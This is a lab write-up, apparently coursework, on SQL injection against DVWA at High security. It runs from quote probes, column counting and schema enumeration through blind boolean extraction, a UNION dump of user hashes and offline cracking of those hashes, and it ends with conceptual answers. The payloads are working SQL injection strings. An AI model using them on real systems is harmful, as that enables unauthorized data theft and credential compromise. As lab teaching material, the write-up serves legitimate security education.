# Part C — DVWA SQL Injection (Security Level: **High**)

**Module:** DVWA → SQL Injection
**Goal:** Fully compromise the authentication database using **UNION-based** (non-blind)
and **purely blind boolean-based** SQL Injection, *without* relying on raw database
error messages.

> ⚠️ **Scope reminder:** every step below is performed **inside your own local DVWA lab only**
> (e.g. `http://localhost/dvwa` or `http://127.0.0.1/DVWA`). These techniques must never be
> run against any external or live system.

---

## Lab setup (one-time)

1. Log in to DVWA (default `admin` / `password`).
2. **DVWA Security → High → Submit.**
3. Go to **SQL Injection**.
4. At High the page shows a link **“Click here to change your ID”** which opens a small
   pop-up window. That pop-up is where your input goes; the result is shown back on the main
   SQL Injection page.

All payloads below are typed into that **pop-up “User ID” field**, then you read the result
on the main page.

---

## Stage 1 — Access mapping (View Source)

Click **View Source** on the High page. The relevant PHP is:

```php
// session-input.php  (the pop-up)
$_SESSION['id'] = $_REQUEST['id'];   // NO sanitisation at all

// SQLi High page
if (isset($_SESSION['id'])) {
    $id = $_SESSION['id'];
    $query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);
    // errors are NOT echoed back verbosely
}
```

**How input reaches the query / difference from Low & Medium:**

| Level | Input mechanism | Notable defence |
|-------|-----------------|-----------------|
| Low | `id` passed directly in the **URL** (`?id=1&Submit=Submit`) | none |
| Medium | `id` sent by **POST** from a dropdown | `mysqli_real_escape_string()` + the dropdown tries to hide the field |
| **High** | `id` is set in a **separate pop-up window**, stored in `$_SESSION['id']`, and read by a *different* page | **`LIMIT 1`** appended; verbose errors suppressed; input submission is **decoupled** from result display |

So at High the payload is still inserted unsanitised into the string, but (a) you submit it in
one window and read results in another, (b) the `LIMIT 1` forces you to **comment out** the rest
of the query, and (c) you can’t rely on seeing SQL errors.

---

## Stage 2 — Confirm injectability

**Quote probe** (break the string):

```sql
1'
```
→ The query becomes `... user_id = '1'' LIMIT 1;` which is malformed. The normal
“First name / Surname” output disappears / behaves abnormally → something is wrong with the quoting.

**Boolean confirmation (no error needed)** — always-true vs always-false:

```sql
1' AND '1'='1
```
→ returns **admin** (First name: admin). *(TRUE)*

```sql
1' AND '1'='2
```
→ returns **nothing**. *(FALSE)*

Two identical requests differing only in a logically true/false condition give **different
results** ⇒ the input is injectable, confirmed without any error message.

---

## Stage 3 — Determine the column count (`ORDER BY`)

Instead of blindly trying `UNION SELECT 1`, `1,2`, `1,2,3`… we probe with `ORDER BY`, which
sorts by the *n-th* column and errors once *n* exceeds the real column count. We comment out the
trailing `' LIMIT 1;` with `#`:

```sql
1' ORDER BY 1 #     -- OK  (output normal)
1' ORDER BY 2 #     -- OK  (output normal)
1' ORDER BY 3 #     -- FAILS (no/!broken output)  → there is no 3rd column
```

⇒ The query returns **2 columns** (`first_name`, `last_name`).

---

## Stage 4 — Identify the back end

Make the original row return nothing (`id = 0`) so only our injected row shows, and `#` strips
the `LIMIT 1`:

```sql
0' UNION SELECT @@version, database() #
```
→ **First name:** `10.x.x-MariaDB` (or `5.7.x` MySQL) · **Surname:** `dvwa`

```sql
0' UNION SELECT user(), @@version_compile_os #
```
→ current DB user (e.g. `dvwa@localhost`) and the OS.

**Result:** DBMS = **MySQL/MariaDB**, version as shown, current database = **`dvwa`**.

---

## Stage 5 — Enumerate the schema (information_schema)

**All tables in the current database:**

```sql
0' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = database() #
```
→ `guestbook`, **`users`**

**All columns in the `users` table:**

```sql
0' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema = database() AND table_name = 'users' #
```
→ `user_id`, `first_name`, `last_name`, `user`, **`password`**, `avatar`, `last_login`, `failed_login`

Now we know the exact columns to dump — nothing was assumed from memory.

---

## Stage 6 — Blind boolean extraction (purely true/false)

Goal: recover one value — here the **length of the `admin` password hash**, then its **first
character** — using only conditions that return *user found* (TRUE) vs *nothing* (FALSE). No data
and no error text is ever reflected.

### 6a. Find the hash length

```sql
1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') = 16 #   → FALSE (no row)
1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') = 32 #   → TRUE  (admin shown)
```
⇒ length = **32** characters → consistent with an **MD5** hex hash.

### 6b. Recover the first character (binary search on ASCII)

The first char of the admin hash; narrow its ASCII code with true/false probes:

```sql
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 77  #  → FALSE
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 50  #  → TRUE
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 53  #  → FALSE
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 52  #  → TRUE
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) = 53  #  → TRUE
```
ASCII 53 = character **`5`** ⇒ the hash starts with `5…`
(Repeat `SUBSTRING(...,2,1)`, `(...,3,1)`, … to walk the whole hash. Full hash below
is confirmed much faster with the UNION dump in Stage 7.)

This proves data can be extracted one bit of truth at a time, with **zero** data or error text
in the response.

---

## Stage 7 — Full extraction (UNION-based dump)

```sql
0' UNION SELECT user, password FROM users #
```

To also show the real names:

```sql
0' UNION SELECT concat(first_name,' ',last_name,' [',user,']'), password FROM users #
```

**Full username + password-hash dump (DVWA defaults):**

| user_id | first / last | username | password (MD5) |
|--------:|--------------|----------|----------------|
| 1 | admin admin | **admin** | `5f4dcc3b5aa765d61d8327deb882cf99` |
| 2 | Gordon Brown | **gordonb** | `e99a18c428cb38d5f260853678922e03` |
| 3 | Hack Me | **1337** | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| 4 | Pablo Picasso | **pablo** | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| 5 | Bob Smith | **smithy** | `5f4dcc3b5aa765d61d8327deb882cf99` |

---

## Stage 8 — Offline cracking (CrackStation.net)

Paste the hashes into <https://crackstation.net> (unsalted-MD5 lookup):

| username | MD5 hash | cracked plaintext | cracks easily? |
|----------|----------|-------------------|----------------|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** | ✅ instant |
| gordonb | `e99a18c428cb38d5f260853678922e03` | **abc123** | ✅ instant |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` | **charley** | ✅ instant |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` | **letmein** | ✅ instant |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** | ✅ instant (same hash as admin) |

All five crack instantly because they are **common dictionary words hashed with unsalted MD5**.
Note that `admin` and `smithy` share the **identical hash** — a direct consequence of MD5 being
unsalted (same input → same output).

---

## Query log (every query, in order)

| # | Query (typed in the pop-up ID field) | What it revealed |
|---|--------------------------------------|------------------|
| 1 | `1'` | Breaks the quoting → input is unsanitised |
| 2 | `1' AND '1'='1` | TRUE → returns admin |
| 3 | `1' AND '1'='2` | FALSE → returns nothing (confirms injection) |
| 4 | `1' ORDER BY 1 #` | OK |
| 5 | `1' ORDER BY 2 #` | OK |
| 6 | `1' ORDER BY 3 #` | Fails → 2 columns |
| 7 | `0' UNION SELECT @@version, database() #` | DB version + current DB = `dvwa` |
| 8 | `0' UNION SELECT user(), @@version_compile_os #` | DB user + OS |
| 9 | `0' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema=database() #` | tables: `guestbook`, `users` |
| 10 | `0' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema=database() AND table_name='users' #` | columns incl. `user`, `password` |
| 11 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin')=32 #` | TRUE → hash length 32 |
| 12 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1))>52 #` → `=53 #` | first hash char = `5` (blind) |
| 13 | `0' UNION SELECT user, password FROM users #` | full username + hash dump |

---

## Answers to the six questions

**1. Why does High security change where your input is sent, and why does that matter?**
At High the ID is submitted through a **separate pop-up form** and stored in `$_SESSION['id']`;
the results page reads it from the session, not from the current request. Input submission and
result display are **decoupled**, so you can’t just stuff a payload into the results-page URL —
you inject in one window and observe in another. Combined with the added `LIMIT 1` and suppressed
errors, this is meant to slow down automated/URL-based attacks and push you toward manual,
comment-aware, often blind techniques.

**2. Difference between `--` and `#`, and which worked here?**
Both are single-line comments in MySQL. `--` is the SQL-standard comment but MySQL requires a
**whitespace (or control char) immediately after it** (`-- `), which is easy to lose in a form
field and can silently break the payload. `#` is MySQL-specific and needs **no trailing space**.
Here **`#` worked cleanly** for commenting out the trailing `' LIMIT 1;`, avoiding the
“missing trailing space” pitfall of `-- `.

**3. What does `information_schema` give you, and why is it useful?**
It is the DBMS’s built-in **metadata catalogue** — it lists every database, table and column the
account can see (`information_schema.tables`, `information_schema.columns`). During injection it
lets you **discover the exact schema** (that a `users` table and a `password` column exist) instead
of guessing names, which is what makes a targeted dump possible.

**4. Why is UNION-based injection only possible once you know the exact column count?**
`UNION` stitches the results of two `SELECT`s together, and SQL requires **both SELECTs to return
the same number of columns** (with compatible types). If the counts differ the DBMS rejects the
whole query (“different number of columns”) and you get no data. So you must first determine the
count (via `ORDER BY n`) before a `UNION SELECT` can succeed.

**5. Why use a blind technique in Stage 6 if UNION worked in Stage 7?**
Blind boolean extraction is the method for when the query’s output is **not reflected** on the page
and **no error** is shown — you infer each value purely from a TRUE/FALSE difference in behaviour.
Stage 6 demonstrates that skill (and models real-world targets where UNION output isn’t displayed
or UNION is filtered). UNION in Stage 7 is faster **when** output happens to be reflected, but you
can’t always count on that, so both techniques are worth proving.

**6. What hashing algorithm does DVWA use, and what makes it weak?**
DVWA stores passwords as **unsalted MD5** (32-hex-char digests). MD5 is weak for passwords because
it is **extremely fast** (billions of guesses/second on a GPU), has **no salt** (so identical
passwords produce identical hashes — see admin/smithy — and rainbow tables / lookup sites crack them
instantly), and is **cryptographically broken** (collisions). Password storage should instead use a
slow, salted algorithm such as **bcrypt, scrypt or Argon2**.
